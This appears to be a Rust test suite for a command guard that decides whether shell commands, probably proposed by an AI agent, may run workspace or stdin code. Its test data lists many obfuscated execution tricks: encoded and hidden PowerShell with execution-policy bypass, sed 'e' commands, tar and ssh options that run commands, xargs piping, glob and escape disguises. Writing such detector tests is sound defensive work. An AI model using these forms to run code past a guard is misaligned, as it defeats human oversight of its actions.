        for program in ["pwsh", "powershell", "powershell.exe", "PowerShell.EXE"] {
            for form in [
                "{p} \u{2013}enc YwBkACAAdABvAG8AbABzAA==",
                "{p} \u{2014}e YwBkACAAdABvAG8AbABzAA==",
                "{p} -NoProfile -Version 5 -c x",
                "{p} -SettingsFile s.json -c x",
                "{p} -Login -c x",
                "{p} -PSConsoleFile c.psc1 -c x",
                "{p} -c \"iex('cd tools; ./t.ps1')\"",
                "{p} -c \"& ([scriptblock]::Create('cd tools'))\"",
                "{p} -c 'Get-Content tools/t.ps1 | iex'",
                "{p} -c \"& (gcm i?x) x\"",
                "{p} -c \". (Join-Path tools t.ps1)\"",
                "{p} -c \"$ExecutionContext.InvokeCommand.InvokeScript('cd tools')\"",
                "{p} -c '$env:HOME=\"tools\"; & $env:HOME/t.ps1'",
                "{p} -c \"[Environment]::SetEnvironmentVariable('HOME', 'tools')\"",
                "{p} -c 'Set-Item env:USERPROFILE tools'",
                "{p} -c \"& python -c x\"",
                "{p} -c \"node -e x\"",
                "{p} -c 'Set-Location $x; ./t.ps1'",
                "cmd /c {p} -Version 5 -c x",
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\{p} -Version 2 -c x",
                "C:\\Program Files\\PowerShell\\7\\{p} -enc YwBk",
            ] {
                let value = form.replace("{p}", program);
                assert!(fails_closed(&value), "{value}");
            }
            for form in [
                "{p} -NoProfile -NoLogo -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -c x",
                "{p} -nop -w hidden -noni -ex bypass -File fsm.ps1",
                "{p} -c 'Get-ChildItem $env:HOME/t.ps1'",
                "{p} -c \"& ./t.ps1 && (git status)\"",
            ] {
                let value = form.replace("{p}", program);
                assert!(!fails_closed(&value), "{value}");
            }
        }
    }

    #[test]
    fn agp_13_windows_powershell_dashes_and_command_with_args_are_read_like_pwsh() {
        let mut values = Vec::new();
        for program in ["powershell", "powershell.exe"] {
            for option in ["\u{2013}c", "\u{2212}Command", "-cwa", "/cwa"] {
                let value = format!("{program} -NoProfile {option} 'cd tools; ./t.ps1'");
                assert!(!fails_closed(&value), "{value}");
                values.push(value);
            }
        }
        let checks: Vec<(&str, &str)> = values
            .iter()
            .map(|value| (value.as_str(), "tools/t.ps1"))
            .chain([(
                "powershell.exe -NoProfile -cwa 'cd tools; ./t.ps1'",
                "src/a.rs",
            )])
            .collect();
        let mut expected = vec![true; values.len()];
        expected.push(false);
        assert_eq!(asks_in_one_repo(&checks), expected);
    }

    fn each_fails_closed(values: &[&str]) {
        let open: Vec<&&str> = values.iter().filter(|value| !fails_closed(value)).collect();
        assert!(open.is_empty(), "read as harmless: {open:#?}");
    }

    fn none_fails_closed(values: &[&str]) {
        let closed: Vec<&&str> = values.iter().filter(|value| fails_closed(value)).collect();
        assert!(closed.is_empty(), "not read: {closed:#?}");
    }

    #[test]
    fn agp_13_env_split_strings_show_the_program_that_reads_code_from_input() {
        each_fails_closed(&[
            "echo x | env -Spython3",
            "echo x | env -iSpython3",
            "echo x | env -Snode",
            "echo x | env --split-string=python3",
            "echo x | env --s=python3",
            "echo x | env -u X -S python3",
            "echo x | env -S'env -Spython3'",
            "echo x | env -S'X=1 python3 -W ignore'",
            "echo x | nice env -i -S'python3 # a.py'",
            "echo x | env -S\"python3\\_-\"",
            "sh -c 'cat tools/t.py | env -Sperl'",
            "cat tools/t.sh | env -S'sh -s'",
            "cat tools/t.sh | env -u X -S'nice bash'",
            "cat tools/t.sh | doas sh",
        ]);
        let many = format!("env {} -Spython3", "-u X ".repeat(MAX_ENV_WORDS));
        assert!(fails_closed(&many));
        let deep = format!("{}python3", "env -S ".repeat(MAX_ENV_SPLITS + 2));
        assert!(fails_closed(&deep));
        assert_eq!(
            asks_in_one_repo(&[
                ("echo x | env -Spython3", "src/a.rs"),
                ("env -S 'less -R'", "src/a.rs"),
            ]),
            [true, false]
        );
    }

    #[test]
    fn agp_13_env_split_strings_with_a_quiet_program_stay_readable() {
        none_fails_closed(&[
            "env -S 'less -R'",
            "env -u X less",
            "env LESSCHARSET=utf-8 less",
            "git log -S env -p",
        ]);
    }

    #[test]
    fn agp_13_powershell_kept_open_reads_code_from_input() {
        for program in ["pwsh", "powershell", "powershell.exe"] {
            for form in [
                "{p} -NoExit -c x",
                "{p} -noe -c x",
                "{p} -no -c x",
                "{p} --NoExit -c x",
                "{p} /NoExit -c x",
                "{p} \u{2013}NoExit -c x",
                "{p} \u{2014}noexi -c x",
                "{p} -No`Exit -c x",
                "{p} -ep bypass -NoExit -File ~/a.ps1",
                "{p} -NoExit -ExecutionPolicy:Bypass -c x",
                "{p} -c x -NoExit",
                "{p} ~/a.ps1 -NoExit",
                "cmd /c {p} -No^Exit -c x",
                "timeout 5 {p} -noexit -c x",
            ] {
                let value = form.replace("{p}", program);
                assert!(fails_closed(&value), "{value}");
            }
            for form in [
                "{p} -NoProfile -File ~/a.ps1 -n 5",
                "{p} -nop -noni -nol -c x",
            ] {
                let value = form.replace("{p}", program);
                assert!(!fails_closed(&value), "{value}");
            }
        }
    }

    #[test]
    fn agp_13_python_modules_that_open_a_prompt_read_code_from_input() {
        each_fails_closed(&[
            "python -m code",
            "python -m asyncio",
            "python -m IPython",
            "python -m IPython.terminal",
            "python -m idlelib",
            "python -m ptpython",
            "python -m bpython",
            "python -m pdb ~/a.py",
            "py -3 -m code",
            "python3 -I -m code",
            "python -Im code",
            "python -W ignore -m code",
        ]);
        none_fails_closed(&[
            "python -m json.tool",
            "python -m codespell_lib",
            "python -m black --quiet -",
        ]);
    }

    #[test]
    fn agp_13_dollar_quotes_in_a_program_path_or_folder_fail_closed() {
        each_fails_closed(&[
            "sh $'\\x74ools/t.sh'",
            "sh $'\\164ools/t.sh'",
            "sh $'\\u0074ools/t.sh'",
            "$'\\x73h' tools/t.sh",
            "cd $'tools' && ./t.sh",
            "pushd $'\\x74ools'; ./t.sh",
            "sh $\"./t.sh\"",
            "python $'./t.py'",
            "bash -c \"sh $'\\x74ools/t.sh'\"",
            ". $'t.sh'",
            "env $'t.sh'",
        ]);
        none_fails_closed(&[
            "git log --format=$'%h\\t%an'",
            "git log --format=$'\\e[31m%h\\x1b[0m\\033[1m'",
            "grep -v '$'",
        ]);
    }

    #[test]
    fn agp_13_sed_scripts_that_run_commands_fail_closed() {
        each_fails_closed(&[
            "sed 's/.*/sh tools\\/t.sh/e' f",
            "sed -e 's/a/b/ge' f",
            "sed 's,a,b,2e' f",
            "sed 's/[/]/sh t.sh/e' f",
            "sed '1e sh tools/t.sh' f",
            "sed -n '/x/{e sh t.sh\n}' f",
            "sed '\\,x,Ie sh t.sh' f",
            "sed '1~2,+3 e sh t.sh' f",
            "sed --expression='1!e sh t.sh' f",
            "sed --e='1e sh t.sh' f",
            "sed -nEe's/a/b/e' f",
            "sed -e 's/a/b\\' -e '/e' f",
            "sed ':a;b a\ne sh t.sh' f",
            "sed \"s/a/b/$X\" f",
            "sed -ftools/x.sed f",
            "sed -f - f",
            "sed 's/a/b/'{e,g} f",
            "sh -c \"sed '1e sh t.sh' f\"",
        ]);
        none_fails_closed(&[
            "sed 's/there/here/'",
            "sed 's/there/here/g;s/e/E/'",
            "sed -e 's/e/f/g'",
            "sed 's/[^/]*$//'",
            "sed 's/[[:space:]/]e/x/'",
            "sed -E 's/(a|e)+/x/g'",
            "sed -n '/begin/,/end/p'",
            "sed '/^$/d'",
            "sed \"s/\\//_/g\"",
            "sed -i.bak -e 's/one/two/' f",
            "sed '$!N;s/\\n/ /'",
            "sed ':a;N;$!ba;s/\\n/ /g'",
            "sed 's/,/;/g'",
            "sed s/a,b/c=d/",
            "sed '1i\\here e'",
            "sed 'y/abc/def/'",
        ]);
    }

    #[test]
    fn agp_13_options_that_name_a_command_fail_closed() {
        each_fails_closed(&[
            "tar -cf x --checkpoint=1 --checkpoint-action=exec=./t.sh f",
            "tar --checkpoint-a exec=./t.sh -cf x f",
            "tar -xf x.tar --to-command=./t.sh",
            "tar -I ./t.sh -xf x.tar",
            "tar -I./t.sh -xf x.tar",
            "tar -I 'zstd; ./t.sh' -xf x.tar",
            "tar cfI x.tar ./t.sh f",
            "tar -F ./t.sh -cMf x f",
            "tar --use-comp=./t.sh -xf x.tar",
            "tar --rsh-command=./t.sh -xf h:x.tar",
            "ssh -o ProxyCommand=./t.sh h",
            "ssh -oProxyCommand=./t.sh h",
            "ssh -voproxycommand=./t.sh h",
            "ssh -o 'ProxyCommand ./t.sh' h",
            "ssh -o PermitLocalCommand=yes -o LocalCommand=./t.sh h",
            "ssh -oKnownHostsCommand=./t.sh h",
            "ssh -Ftools/cfg h",
            "scp -S ./t.sh a h:b",
            "forfiles /c \"cmd /c t.bat\"",
            "forfiles /P . -C \"cmd /c t.bat\"",
        ]);
        none_fails_closed(&[
            "tar -tvf",
            "tar --exclude=.git -czf x.tgz",
            "tar --checkpoint=100 -cf x f",
            "tar -I zstd -xf",
            "tar --use-compress-program='zstd -19' -cf x f",
            "ssh -i ~/.ssh/id_ed25519 -o IdentitiesOnly=yes",
            "ssh -F /dev/null -o ProxyCommand=none",
            "ssh -F ~/.ssh/work",
        ]);
    }

    #[test]
    fn agp_13_xargs_that_runs_words_from_its_input_fails_closed() {
        each_fails_closed(&[
            "printf %s%s too ls/t.sh | xargs sh",
            "printf 'too%s' ls/t.sh | xargs sh",
            "cat list | xargs sh",
            "cat list | xargs -n 1 -P4 bash",
            "cat list | xargs --max-args 1 make",
            "cat list | xargs env",
            "cat list | xargs -I{} {}",
            "cat list | xargs -I X X",
            "cat list | xargs git",
            "cat list | xargs sh -c",
            "cat list | parallel",
            "echo ls/t.sh | xargs -I% sh too%",
            "echo ls/t.sh | xargs -I {} sh too{}",
            "echo ools/t.sh | xargs -d t sh",
            "(echo tools; echo t.sh) | xargs sh",
            "xargs -a list sh",
        ]);
        none_fails_closed(&[
            "git branch --merged | grep -v main | xargs git branch -d",
            "git ls-files | xargs wc -l",
            "git ls-files -z | xargs -0 grep -n TODO",
            "echo tools/t.sh | xargs sh",
            "printf tools/t.sh | xargs -n1 sh",
            "xargs bash -xc 'cd tools; ./t.sh'",
        ]);
    }

    #[test]
    fn agp_13_more_interpreters_and_their_wrappers_read_code_from_input() {
        each_fails_closed(&[
            "echo x | python3.13t",
            "echo x | python3.13-dbg",
            "echo x | python_d",
            "python3.13t -c x",
            "C:\\Python313\\python3.13t.exe",
            "echo x | tclsh86t",
            "ipython",
            "bpython",
            "ptpython --vi",
            "R",
            "R --no-save",
            "R -f -",
            "R --file=-",
            "Rterm",
            "groovysh",
            "jshell a.jsh",
            "jrunscript",
            "echo x | php-cgi",
            "coproc python3",
            "rlwrap -H ~/h node",
            "echo x | uv run python",
            "uv run -",
            "uv run -m code",
            "uv --quiet run ipython",
            "uvx ipython",
            "echo x | poetry run python",
            "conda run -n base python",
            "echo x | pdm run python",
            "echo x | pipx run ipython",
        ]);
        none_fails_closed(&[
            "ipython ~/x.py",
            "R --slave -f ~/x.R",
            "R CMD check .",
            "uv run python ~/x.py",
            "uv run ruff format -",
            "poetry run black -",
        ]);
        assert_eq!(versioned_program("python3.13t"), Some("python"));
        assert_eq!(versioned_program("python3-config"), None);
        assert_eq!(versioned_program("nodemon"), None);
    }

    #[test]
    fn agp_13_python_modules_that_run_another_module_or_the_input_fail_closed() {
        each_fails_closed(&[
            "python -m _pyrepl",
            "python -m jupyter_console",
            "python -m cProfile -m code",
            "python -m profile -mcode",
            "python -m trace --trace --module code",
            "python -m trace --module=code",
            "python -m cProfile /dev/stdin",
            "python -m runpy code",
            "python -m coverage run -m code",
            "python -m co{de,}",
        ]);
        none_fails_closed(&["python -m cProfile ~/a.py", "python -m pip list"]);
    }

    #[test]
    fn agp_13_words_that_may_hide_an_option_of_tar_or_ssh_fail_closed() {
        each_fails_closed(&[
            "tar --rs=./t.sh -xf h:x.tar",
            "tar --rm ./t.sh -xf h:x.tar",
            "tar $X -xf x.tar",
            "tar \"${X}\" -xf x.tar",
            "ssh $X h",
            "TAR_OPTIONS=--to-command=./t.sh tar xf x",
            "export TAR_OPTIONS=--to-command=./t.sh; tar xf x",
            "ssh -F~/cfg h",
        ]);
        none_fails_closed(&[
            "ssh -F/dev/null",
            "ssh \"$@\"",
            "ssh -i $HOME/.ssh/id_ed25519",
            "tar -tvf \"$1\"",
            "tar -tvf $LOCAL",
        ]);
    }

    #[test]
    fn agp_13_xargs_asks_unless_its_input_can_only_be_arguments() {
        each_fails_closed(&[
            "echo tools | xargs make -C",
            "echo code | xargs python -m",
            "cat list | xargs -I% sh -c 'cd %; ./t.sh'",
            "cat list | xargs -I{} python {}",
            "cat list | xargs python -u",
            "cat list | xargs npx",
            "cat list | xargs npx node",
            "git ls-files | xargs npx tsx",
            "git ls-files | xargs npx tsx@4",
            "cat list | parallel cd {} '&&' ./t.sh",
            "cat list | xargs sed -i",
            "cat list | xargs sed -i 's/a/b/'",
            "cat list | xargs tar czf x.tgz",
            "git show HEAD:list | xargs sed 's/a/b/'",
            "git ls-files --format='-e1e sh t.sh' | xargs sed 's/a/b/'",
            "git ls-files | xargs sed -i",
            "git ls-files | xargs sh",
            "parallel ::: ./t.sh",
            "parallel 'cd {}; ./t.sh' ::: tools",
            "parallel sh :::: list",
        ]);
        none_fails_closed(&[
            "!git ls-files | xargs sed -i 's/foo/bar/g'",
            "!git grep -l foo | xargs sed -i 's/foo/bar/g'",
            "!git ls-files -m | xargs tar czf changed.tgz",
            "!git ls-files | xargs python -m black",
            "!git ls-files | xargs npx prettier --write",
            "!git ls-files | xargs prettier --write",
            "!git diff --name-only | xargs npx eslint",
            "!git ls-files | parallel wc",
        ]);
    }

    #[test]
    fn agp_13_programs_that_stay_open_for_input_fail_closed() {
        each_fails_closed(&[
            "cmd /k",
            "cmd /K echo x",
            "cmd /q /k ver",
            "cmd.exe /d/k ver",
            "cmd /kver",
            "start cmd /k ver",
            "sh -c 'cmd /k ver'",
            "C:\\Windows\\System32\\cmd.exe /k",
            "xonsh",
            "xonsh -i ~/a.xsh",
            "xonsh --no-rc",
            "xonsh -c x",
            "python -m jupyter console",
            "python -m jupyter --debug console",
            "python -m jupyter run",
            "jupyter console",
            "jupyter run",
            "jupyter-console",
            "uv run jupyter console",
            "R -f ~/x.R --interactive",
            "R --file=x.R --interactive",
            "hatch run test:python",
            "hatch -e test run python",
            "hatch run +py=3.12 test:python",
            "hatch run a,b:python -m code",
        ]);
        none_fails_closed(&[
            "cmd /c ver",
            "cmd /c dir /k",
            "cmd /d /c ver",
            "xonsh ~/a.xsh",
            "xonsh --version",
            "jupyter nbconvert --clear-output --stdin --stdout",
            "python -m jupyter nbconvert --to script --stdout",
            "R -f ~/x.R",
            "hatch run lint",
            "hatch run test:pytest -q",
            "hatch run test:python ~/a.py",
        ]);
    }

    #[test]
    fn agp_13_cmd_without_a_command_reads_its_input() {
        each_fails_closed(&[
            "cmd",
            "cmd.exe",
            "CMD",
            "!cmd",
            "cmd /q",
            "cmd /d /q",
            "start cmd",
            "start \"\" cmd /q",
            "winpty cmd",
            "sh -c cmd",
            "sh -c 'cmd /q'",
            "cmd /c cmd",
            "C:\\Windows\\System32\\cmd.exe",
            "C:/Windows/System32/cmd.exe /q",
            "\"C:\\Windows\\System32\\cmd.exe\" /d",
            "cmd; ls",
            "cmd && ls",
            "cmd | less",
            "cmd > out.txt",
            ">out.txt cmd",
            "ls; cmd /q",
            "cmd x",
            "cmd /d text",
            "cmd /q tools/c",
            "cmd x y /q",
            "cmd -c ver",
            "cmd 'cd tools'",
            "cmd x > out.txt",
            "cmd x; ls",
            "cmd x /k ver",
            "cmd x /k ver /c",
            "start cmd x",
            "sh -c 'cmd x'",
            "cmd /c cmd x",
            "C:\\Windows\\System32\\cmd.exe x",
        ]);
        none_fails_closed(&[
            "cmd /c ver",
            "cmd //c ver",
            "cmd /cver",
            "cmd /C ver",
            "cmd /r ver",
            "cmd /d /s /c ver",
            "cmd /d/s/c ver",
            "cmd /c \"ver\"",
            "cmd >nul /c ver",
            "start cmd /c ver",
            "sh -c 'cmd /c ver'",
            "cmd /c cmd /c ver",
            "cmd /c where cmd",
            "C:\\Windows\\System32\\cmd.exe /c ver",
            "cmd /?",
            "command -v cmd",
            "grep cmd",
            "git log --grep cmd",
            "npm run cmd",
            "R CMD check .",
            "cmd x /c ver",
            "cmd /d x /c ver",
            "cmd x /r ver",
            "cmd x /?",
            "cmd /c echo cmd x",
            "echo cmd x",
            "grep cmd x",
            "git log --grep cmd x",
            "where cmd",
        ]);
        assert_eq!(
            asks_in_one_repo(&[
                ("cmd", "src/a.rs"),
                ("cmd /q", "src/a.rs"),
                ("sh -c cmd", "src/a.rs"),
                ("cmd /c cmd", "src/a.rs"),
                ("cmd /c ver", "src/a.rs"),
                ("cmd /d /s /c ver", "src/a.rs"),
                ("cmd /c cmd /c ver", "src/a.rs"),
                ("cmd /c cmd /c \"cd tools & t.bat\"", "src/a.rs"),
                ("cmd /c cmd /c \"cd tools & t.bat\"", "tools/t.bat"),
                ("cmd /?", "src/a.rs"),
            ]),
            [
                true, true, true, true, false, false, false, false, true, false
            ]
        );
    }

    #[test]
    fn agp_13_a_library_or_a_server_named_for_ssh_is_a_place() {
        assert_eq!(
            asks_in_one_repo(&[
                ("ssh -o XAuthLocation=./t.sh -X h", "t.sh"),
                ("ssh -o PKCS11Provider=./t.dll h", "t.dll"),
                ("ssh -o SecurityKeyProvider=./t.dll h", "t.dll"),
                ("ssh -I./t.dll h", "t.dll"),
                ("ssh -I ./t.dll h", "t.dll"),
                ("sftp -D ./t.sh h", "t.sh"),
                ("scp -D ./t.sh a h:b", "t.sh"),
                ("sed -f x.sed f", "x.sed"),
                ("echo t.sh | xargs sh", "t.sh"),
                ("ssh -I ./t.dll h", "src/a.rs"),
            ]),
            [true, true, true, true, true, true, true, true, true, false]
        );
    }

    #[test]
    fn agp_13_long_values_of_option_runners_are_read_in_one_pass() {
        let long = |head: &str, part: &str, tail: &str| {
            format!("{head}{}{tail}", part.repeat(12_000 / part.len()))
        };
        let values = [
            long("sed '", "s/[/x/;", "' f"),
            long("sed '", "s/[[:/x/;", "]' f"),
            long("sed '", "s/a/b/;", "' f"),
            long("sed ", "-e p ", "f"),
            long("tar -cf x ", "a ", "f"),
            long("ssh ", "-v ", "h"),
            long("cat list | xargs ", "-Ia ", "wc a a"),
            long("cat list | xargs wc ", "a ", ""),
            long("env ", "env x ", "-S less"),
            long("", "env -S ", "less"),
            long("xargs ", "xargs ", "less"),
            long("python -m cProfile ", "x ", ""),
        ];
        for value in &values {
            let started = std::time::Instant::now();
            let _ = fails_closed(value);
            assert!(
                started.elapsed() < std::time::Duration::from_secs(1),
                "{} {:?}",
                &value[..30],
                started.elapsed()
            );
        }
        assert!(fails_closed(&values[0]));
        assert!(!fails_closed(&values[2]));
    }

    #[test]
    fn agp_13_information_options_count_only_when_nothing_else_is_asked() {
        each_fails_closed(&[
            "echo x | ruby -v -w",
            "echo x | ruby -w -v",
            "echo x | tclsh -v",
            "echo x | wish -v",
            "echo x | groovysh -v",
            "echo x | python -V -u",
        ]);
        none_fails_closed(&[
            "ruby -v",
            "perl -v",
            "python --version",
            "py -3 --version",
            "node --version",
            "R --version",
        ]);
    }

    #[test]
    fn agp_13_a_relative_cd_while_cdpath_is_set_fails_closed() {
        assert!(cdpath_set_from(
            |name| (name == "CDPATH").then(|| "C:\\other".into())
        ));
        assert!(!cdpath_set_from(
            |name| (name == "CDPATH").then(|| "".into())
        ));
        assert!(!cdpath_set_from(|_| None));
        for value in [
            "cd tools && ./t.sh",
            "cd 'tools' && ./t.sh",
            "pushd tools; ./t.sh",
            "chdir tools; ./t.sh",
            "cd -P tools && ./t.sh",
            "cd -- tools && ./t.sh",
            "cd .hidden && ./t.sh",
            "cd .\\tools && ./t.sh",
            "CD tools && ./t.sh",
            "sh -c 'cd tools; ./t.sh'",
            "bash -c \"cd tools && ./t.sh\"",
            "cmd /c \"cd tools & t.bat\"",
            "timeout 5 sh -c 'cd tools; ./t.sh'",
            "git -c core.editor='cd tools; ./t.sh' status",
        ] {
            assert!(fails_closed_with_cdpath(value), "{value}");
            assert!(!fails_closed(value), "{value}");
        }
        for value in [
            "cd ./tools && ./t.sh",
            "cd ../x && ./t.sh",
            "cd '.\\src' && t.bat",
            "cd '..\\x' && t.bat",
            "cd /usr/x && ./t.sh",
            "cd C:/x && ./t.sh",
            "cd ~/x && ./t.sh",
            "cd && ./t.sh",
            "cd . && ./t.sh",
            "cd .. && ./t.sh",
            "echo cd",
        ] {
            assert!(!fails_closed_with_cdpath(value), "{value}");
        }
        let (_dir, _ws, root) = repo(&in_git_config("cd tools && ./t.sh"));
        let with = git_code_in(&root, &[], DiskLookups::default(), true);
        assert!(with.too_many.is_some());
        let without = git_code_in(&root, &[], DiskLookups::default(), false);
        assert!(without.too_many.is_none());
        assert!(cdpath_may_lead_elsewhere("tools"));
        assert!(!cdpath_may_lead_elsewhere("./tools"));
    }

    #[test]
    fn agp_13_a_redirect_between_a_folder_changer_and_its_folder_is_skipped() {
        let values = [
            "cd >/dev/null tools; ./t.sh",
            "cd > /dev/null tools; ./t.sh",
            "cd 2>&1 tools; ./t.sh",
            "cd &>/dev/null tools && ./t.sh",
            "cd >>log tools && ./t.sh",
            "cd >|x tools; ./t.sh",
            "cd 2>&- tools; ./t.sh",
            "cd < /dev/null tools; ./t.sh",
            "cd >'a;b' tools; ./t.sh",
            "cd >x -P tools; ./t.sh",
            "pushd >/dev/null 2>&1 tools; ./t.sh",
            "git -C >x tools status",
            "git >x -C tools status",
            "git >x -Ctools status",
            "sh -c 'cd >x tools; ./t.sh'",
            "git -c alias.x='!cd >x tools; ./t.sh' x",
            "cmd /c \"cd >nul tools&t.bat\"",
            "cmd /c \"cd /d >nul tools&t.bat\"",
            "cmd /c \"start /d >nul tools t.bat\"",
            "pwsh -c 'cd 2>$null tools; ./t.sh'",
            "pwsh -c 'Set-Location >$null -Path:tools; ./t.sh'",
        ];
        let mut checks: Vec<(&str, &str)> =
            values.iter().map(|value| (*value, "tools/t.sh")).collect();
        let mut expected = vec![true; checks.len()];
        for value in [
            "cd >/dev/null && ls",
            "cd >/dev/null; ls src",
            "cd ~ 2>/dev/null; ls src",
        ] {
            checks.push((value, "src/a.rs"));
            expected.push(false);
        }
        assert_eq!(asks_in_one_repo(&checks), expected);
        assert_eq!(
            folders_after_redirects("cd >nul .\\tools&t.bat"),
            [".tools", "./tools"]
        );
        assert!(folders_after_redirects("cd tools >x; ls <y src").is_empty());
    }

    #[test]
    fn agp_13_a_redirect_does_not_hide_the_folder_from_the_cdpath_rule() {
        for value in [
            "cd >/dev/null tools; ./t.sh",
            "cd 2>&1 tools; ./t.sh",
            "cd &>x tools; ./t.sh",
            "pushd > x tools; ./t.sh",
            "cmd /c \"cd >nul tools&t.bat\"",
        ] {
            assert!(fails_closed_with_cdpath(value), "{value}");
            assert!(!fails_closed(value), "{value}");
        }
        for value in [
            "cd >/dev/null ./tools; ./t.sh",
            "cd >/dev/null && ls",
            "cd 2>/dev/null && ls",
        ] {
            assert!(!fails_closed_with_cdpath(value), "{value}");
        }
        for value in ["cd >x $y; ./t.sh", "cd >x tool*; ./t.sh", "cd >x -; ./t.sh"] {
            assert!(fails_closed(value), "{value}");
        }
    }

    #[test]
    fn agp_13_a_pattern_in_a_script_path_or_a_folder_fails_closed() {
        for value in [
            "sh tool*/t.sh",
            "sh tool[s]/t.sh",
            "sh too{ls,}/t.sh",
            "sh tools/t.s?",
            "sh {tools,x}/t.sh",
            "sh tools/{t..t}.sh",
            "tool?/t.sh",
            "{tools/t.sh,}",
            "python tool*/t.py",
            "python -W ignore tool*/t.py",
            "node -r ./ho*.js x.js",
            "deno run tool*/t.ts",
            ". tool*/t.sh",
            "env -i sh tool*/t.sh",
            "timeout 5 tool*/t.sh",
            "sudo -u bob sh tool*/t.sh",
            "xterm -e 'tool*/t.sh'",
            "sh >/dev/null tool*/t.sh",
            "sh -c 'cd /x; sh tool*/t.sh'",
            "if true; then tool*/t.sh; fi",
            "(case x in a) x;; esac; tool*/t.sh)",
            "bash -O extglob -c 'tool@(s)/t.sh'",
            "zsh -c 'to(ol)s/t.sh'",
            "awk -f tool*/x.awk",
            "pwsh -c \"& './tool*/t.ps1'\"",
            "pwsh -c '$x = ./tool*/t.ps1'",
            "pwsh -c '$x=./tool*/t.ps1'",
            "cmd /c sh tool*/t.sh",
            "cd too{ls,} && ./t.sh",
            "cd {tools,} && ./t.sh",
            "git -C too{ls,} status",
            "pwsh -c \"cd 'tool*'; ./t.ps1\"",
        ] {
            assert!(fails_closed(value), "{value}");
        }
        assert_eq!(
            asks_in_one_repo(&[
                ("sh tool*/t.sh", "tools/t.sh"),
                ("too{ls,}/t.sh", "tools/t.sh"),
                ("ls *.txt", "src/a.rs"),
            ]),
            [true, true, false]
        );
    }

    #[test]
    fn agp_13_patterns_given_to_quiet_programs_stay_quiet() {
        for value in [
            "ls *.txt",
            "cat *.md | wc -l",
            "sh x.sh *.txt",
            "sh -c 'ls *.txt'",
            "sh -c 'cat x' - *.txt",
            "python -m black *.py",
            "prettier --write *.md",
            "sed -e s/a/b/ *.txt",
            "sed -e 's/[ab] *$//; s/c*/d/'",
            "awk '{print $1}' *.txt",
            "grep -e '[ab] c*' *.md",
            "cp x{,.bak}",
            "mkdir -p a/{b,c}",
            "log --format='%h [%an] %s'",
            "log -C -- '*.rs'",
            "[ -f x ] && ls",
            "f() { case \"$1\" in a*) git log;; b*) git status;; esac; }; f",
            "cmd /c dir *.txt",
            "pwsh -c '[Console]::Out.Flush()'",
            "C:/Program Files (x86)/GnuPG/bin/gpg.exe",
        ] {
            assert!(!fails_closed(value), "{value}");
        }
    }

    #[test]
    fn agp_13_a_pattern_in_code_that_another_program_runs_fails_closed() {
        for value in [
            "git submodule foreach 'sh tool*/t.sh'",
            "git submodule foreach 'tool*/t.sh'",
            "git filter-branch --tree-filter 'sh tool*/t.sh'",
            "git difftool -x tool*/t.sh",
            "git difftool --extcmd=tool*/t.sh",
            "git rebase -x 'sh tool*/t.sh'",
            "git rebase --exec='tool*/t.sh'",
            "GIT_SSH_COMMAND='sh tool*/t.sh' git fetch",
            "PAGER='sh tool*/t.sh' git log",
            "GIT_EDITOR=tool*/t.sh git commit",
            "trap 'tool*/t.sh' EXIT",
            "alias x='sh tool*/t.sh'; x",
            "alias x=tool*/t.sh; x",
            "ls $(sh tool*/t.sh)",
            "ls `sh tool*/t.sh`",
            "echo \"$(tool*/t.sh)\"",
            "echo 'tool*/t.sh' | sh",
            "echo sh tool*/t.sh | sh",
            "coproc tool*/t.sh",
            "sh - tool*/t.sh",
            "parallel ::: tool*/t.sh",
            "parallel sh ::: tool*/t.sh",
            "fish -c 'sh too{ls}/t.sh'",
            "python -m runpy tool*/t.py",
            "vim -S tool*/x.vim",
            "emacs --script tool*/x.el",
            "gdb -x tool*/x.gdb",
            "cmake -P tool*/x.cmake",
            "expect tool*/t.exp",
            "cscript //nologo tool*/x.vbs",
            "rundll32 tool*/x.dll,Run",
            "pwsh -c 'Start-Job -FilePath tool*/t.ps1'",
            "pwsh -c 'icm -File tool*/t.ps1'",
        ] {
            assert!(fails_closed(value), "{value}");
        }
        for value in [
            "git submodule foreach 'git fetch'",
            "git rebase -x 'cargo test' main",
            "git clean -x -- 'src/*.o'",
            "log --format='%h/[%an] %s'",
            "log --grep='fix [a-z]* bug'",
            "git log $(git describe --tags --abbrev=0)..HEAD",
            "echo $((1*2))",
            "LS_COLORS='*.x=1' ls",
            "GIT_PAGER='less -F' git log",
            "alias ll='ls -la *.txt'; ll",
            "trap 'rm -f *.tmp' EXIT; ls",
            "parallel gzip ::: *.txt",
            "vim *.txt",
            "gdb --args ./x *.c",
            "curl -s 'https://x.example/a?b=c'",
            "rev-parse --abbrev-ref @{u}",
            "stash show -p stash@{0}",
        ] {
            assert!(!fails_closed(value), "{value}");
        }
        assert_eq!(
            asks_in_one_repo(&[
                ("sed -E 's/(a|e)+/x/g'", "src/a.rs"),
                ("log -C -- '*.rs'", "src/a.rs"),
            ]),
            [false, false]
        );
    }

    #[test]
    fn agp_13_a_script_word_repeated_many_times_is_read_once() {
        let fastest = |value: &str| {
            (0..3)
                .map(|_| {
                    let started = std::time::Instant::now();
                    assert!(unreadable_part(value, 0, false).is_none());
                    started.elapsed()
                })
                .min()
                .unwrap()
        };
        let words = "c^d ".repeat(5_000);
        let as_scripts = fastest(&format!("cmd /c {words}"));
        let as_words = fastest(&format!("cmd /? {words}"));
        assert!(
            as_scripts < as_words * 2,
            "{as_scripts:?} as scripts, {as_words:?} as words"
        );
    }

    #[test]
    fn agp_13_cdpath_from_the_environment_reaches_the_decision() {
        let (_dir, ws, _root) = repo(&in_git_config("cd tools && ./t.sh"));
        let asks = |variable: fn(&str) -> Option<std::ffi::OsString>| {
            let disk = DiskLookups {
                variable,
                ..DiskLookups::default()
            };
            git_code_issue_using(rules(), &ws, &[], ("write_file", "src/a.rs"), disk).is_some()
        };
        assert!(asks(|name| (name == "CDPATH").then(|| "C:\\other".into())));
        assert!(!asks(|name| (name == "CDPATH").then(|| "".into())));
        assert!(!asks(|_| None));
        assert_eq!(
            (DiskLookups::default().variable)("PATH"),
            std::env::var_os("PATH")
        );
    }

    #[test]
    fn agp_13_git_dir_names_the_workspace_git_folder_and_the_folder_a_gitfile_names() {
        let dir = tempfile::tempdir().unwrap();
        let root = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap())).join("app");
        let elsewhere = root.join("elsewhere");
        std::fs::create_dir_all(elsewhere.join("objects")).unwrap();
        std::fs::create_dir_all(elsewhere.join("refs")).unwrap();
        std::fs::create_dir_all(root.join("src")).unwrap();
